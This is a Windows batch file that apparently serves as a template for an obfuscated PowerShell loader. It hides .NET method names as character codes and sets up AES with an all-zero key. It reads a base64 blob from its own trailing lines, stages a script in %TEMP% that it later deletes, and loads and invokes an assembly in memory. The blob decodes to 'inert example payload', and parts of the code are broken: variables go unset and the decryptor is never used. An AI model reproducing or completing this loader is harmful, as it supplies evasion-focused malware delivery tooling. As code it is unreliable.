@echo off
setlocal DisableDelayedExpansion
set "SELFP=%~f0"
set "p0=$nm0=(&{$a0=@();foreach($c0 in @(76,111,97,100)){$a0+=$c0;$a0+=0};[Text.Encoding]::Unicode.GetString([byte[]]$a0)});$nm1=(&{$a1=@();foreach($c1 in @(69,110,116,114,121,80,111,105,110,116)){$a1+=$c1;$a1+=0};[Text.Encoding]::Unicode.GetString([byte[]]$a1)});$nm2=(&{$a2=@();foreach($c2 in @(73,110,118,111,107,101)){$a2+=$c2;$a2+=0};[Text.Encoding]::Unicode.GetString([byte[]]$a2)});$nm3=(&{$a3=@();foreach($c3 in @(67,114,101,97,116,101,68,101,99,114,121,112,116,111,114)){$a3+=$c3;$a3+=0};[Text.Encoding]::Unicode.GetString([byte[]]$a3)});$nm4=(&{$a4=@();foreach($c4 in @(84,114,97,110,115,102,111,114,109,70,105,110,97,108,66,108,111,99,107)){$a4+=$c4;$a4+=0};[Text.Encoding]::Unicode.GetString([byte[]]$a4)});$nm5=(&{$a5=@();foreach($c5 in @(82,101,97,100,65,108,108,76,105,110,101,115)){$a5+=$c5;$a5+=0};[Text.Encoding]::Unicode.GetString([byte[]]$a5)});"
set "p1=$aes=[Security.Cryptography.Aes]::Create();$aes.Key=[Convert]::FromBase64String('AAAAAAAAAAAAAAAAAAAAAA==');$aes.IV=[Convert]::FromBase64String('AAAAAAAAAAAAAAAAAAAAAA==');"
set "p2=$q='';foreach($l in [IO.File]::$nm5($env:SELFP)){if($l.StartsWith('::EXAMPLE::')){$q+=$l.Substring(11)}};"
set "p3=$asm=[Reflection.Assembly]::$nm0([byte[]]$b);$ept=$asm.($nm1);$ept.$nm2($null,$null)"
set "p4=if($env:EXONCE -ne '1'){$env:EXONCE='1';$c0=[Diagnostics.Process]::Start($psi);$c0.StandardInput.Write($env:RUN);return}"
set "RUN=$s=$env:p0+$env:p4+$env:p1+$env:p2+$env:p3;[powershell]::Create().AddScript($s).Invoke()"
set "TF=%TEMP%\example-stage"
>"%TF%" cmd /v:on /c "echo !RUN!"
%SystemRoot%\System32\WindowsPowerShell\v1.0\powershell.exe - <"%TF%"
del /q "%TF%" >nul 2>nul
exit /b
::EXAMPLE::aW5lcnQgZXhhbXBsZSBwYXlsb2Fk
